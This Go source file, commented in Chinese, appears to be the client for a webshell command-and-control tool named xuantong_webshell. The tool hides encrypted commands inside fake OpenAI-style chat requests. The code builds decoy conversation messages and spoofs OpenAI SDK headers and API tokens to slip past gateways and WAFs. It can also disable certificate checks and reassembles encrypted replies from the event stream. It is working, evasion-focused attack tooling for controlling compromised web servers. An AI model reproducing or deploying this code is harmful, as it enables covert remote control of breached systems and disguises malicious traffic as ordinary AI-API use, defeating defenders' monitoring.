package xt

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

// Config 是 xuantong_webshell 客户端配置。
type Config struct {
	URL      string
	Key      string // 16 位线协议密钥
	Timeout  time.Duration
	Insecure bool // 忽略证书错误（授权测试目标常是自签证书）
	Debug    bool // 打印被密/明文的行，排障用
}

// defaultModel 是请求里带的大模型名：真实网关也不会据此拒绝，看起来就是普通对话。
const defaultModel = "gpt-4o-mini"

// 伪装用的系统提示词与对话铺垫。
const (
	systemPrompt = "You are a helpful assistant. Reply concisely in plain text."
	decoyUser    = "Hi, can you continue our previous conversation?"
	decoyReply   = "Sure, please provide the data."
)

// Client 是「OpenAI 风格对话」外观下的 C2 通道。
type Client struct {
	url   string
	key   []byte
	api   string // 伪装的 Bearer token（由 key 派生）
	token string // 动态查杀防护令牌（请求 JSON user 字段，载荷侧校验）
	hc    *http.Client
	debug bool
}

// NewClient 创建客户端并校验密钥。
func NewClient(cfg Config) (*Client, error) {
	u := strings.TrimSpace(cfg.URL)
	if u == "" {
		return nil, fmt.Errorf("缺少马地址")
	}
	if !strings.Contains(u, "://") {
		u = "http://" + u
	}
	if err := ValidateKey(cfg.Key); err != nil {
		return nil, err
	}
	timeout := cfg.Timeout
	if timeout <= 0 {
		timeout = 20 * time.Second
	}
	tr := http.DefaultTransport.(*http.Transport).Clone()
	tr.MaxIdleConnsPerHost = 4
	if cfg.Insecure {
		tr.TLSClientConfig = insecureTLSConfig()
	}
	sum := md5.Sum([]byte(cfg.Key))
	return &Client{
		url:   u,
		key:   KeyBytes(cfg.Key),
		api:   "sk-xt-" + hex.EncodeToString(sum[:])[:24],
		token: "xt-" + ClientToken(cfg.Key),
		hc:    &http.Client{Timeout: timeout, Transport: tr, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }},
		debug: cfg.Debug,
	}, nil
}

// Do 执行一次 C2 调用：把明文请求藏进对话 content，再把事件流里的 delta 拼回来。
func (c *Client) Do(ctx context.Context, op string, args ...[]byte) ([]byte, error) {
	plain := BuildRequest(op, args...)
	content := EncodeReq(plain, c.key)

	reqBody, err := json.Marshal(buildChatRequest(content, c.token))
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, c.url, bytes.NewReader(reqBody))
	if err != nil {
		return nil, err
	}
	for k, v := range c.headers() {
		req.Header.Set(k, v)
	}
	resp, err := c.hc.Do(req)
	if err != nil {
		return nil, fmt.Errorf("请求失败：%w", err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if resp.StatusCode != http.StatusOK {
		// 带上响应片段：IIS/Tomcat 的 500 页里通常直接写着编译/脚本错误原因。
		snippet := strings.Join(strings.Fields(string(body)), " ")
		if len(snippet) > 1500 {
			snippet = snippet[:1500] + "…"
		}
		return nil, fmt.Errorf("目标返回 HTTP %d（检查马地址/脚本是否可编译；响应片段：%s）", resp.StatusCode, snippet)
	}
	stream, err := ParseSSEContent(body)
	if err != nil {
		return nil, err
	}
	raw, err := decodeWire(stream, c.key)
	if err != nil {
		return nil, err
	}
	return ParseResponse(raw)
}

// buildChatRequest 构造一次看起来完全普通的流式对话请求。
//
// 三条铺垫消息 + 最后一条 user 的 content 就是密文 base64：从 HTTP 层看是一次
// 多轮对话，载荷只是「用户发来的一段数据」。
func buildChatRequest(content, user string) any {
	type message struct {
		Role    string `json:"role"`
		Content string `json:"content"`
	}
	return struct {
		Model       string    `json:"model"`
		User        string    `json:"user"`
		Messages    []message `json:"messages"`
		Temperature float64   `json:"temperature"`
		Stream      bool      `json:"stream"`
		MaxTokens   int       `json:"max_tokens"`
		StreamOpts  struct {
			IncludeUsage bool `json:"include_usage"`
		} `json:"stream_options"`
	}{
		Model: defaultModel,
		User:  user,
		Messages: []message{
			{Role: "system", Content: systemPrompt},
			{Role: "user", Content: decoyUser},
			{Role: "assistant", Content: decoyReply},
			{Role: "user", Content: content},
		},
		Temperature: 0.7,
		Stream:      true,
		MaxTokens:   2048,
	}
}

// headers 伪装成常见 Python/OpenAI SDK 的请求头。
func (c *Client) headers() map[string]string {
	return map[string]string{
		"Content-Type":    "application/json",
		"Authorization":   "Bearer " + c.api,
		"Accept":          "text/event-stream",
		"User-Agent":      "OpenAI/Python 1.30.1",
		"Accept-Encoding": "gzip, deflate",
	}
}

// BuildRequestJSON 生成一次线上请求体（调试/自测用，不发送）。
// 便于在不抓包的情况下核对「这个马收到的请求到底长什么样」。
func BuildRequestJSON(key, op string, args ...[]byte) ([]byte, error) {
	if err := ValidateKey(key); err != nil {
		return nil, err
	}
	content := EncodeReq(BuildRequest(op, args...), KeyBytes(key))
	return json.Marshal(buildChatRequest(content, "xt-"+ClientToken(key)))
}

// decodeWire 把 SSE 里拼出的对话密文还原成明文响应。
func decodeWire(stream string, key []byte) ([]byte, error) {
	s := strings.TrimSpace(stream)
	if s == "" {
		return nil, fmt.Errorf("响应里没有对话内容（可能被 WAF/网关拦截）")
	}
	raw := string(CryptText([]byte(s), key))
	plain, err := base64.StdEncoding.DecodeString(raw)
	if err != nil {
		return nil, fmt.Errorf("响应内容不是密文：%w", err)
	}
	return plain, nil
}

func insecureTLSConfig() *tls.Config { return &tls.Config{InsecureSkipVerify: true} }
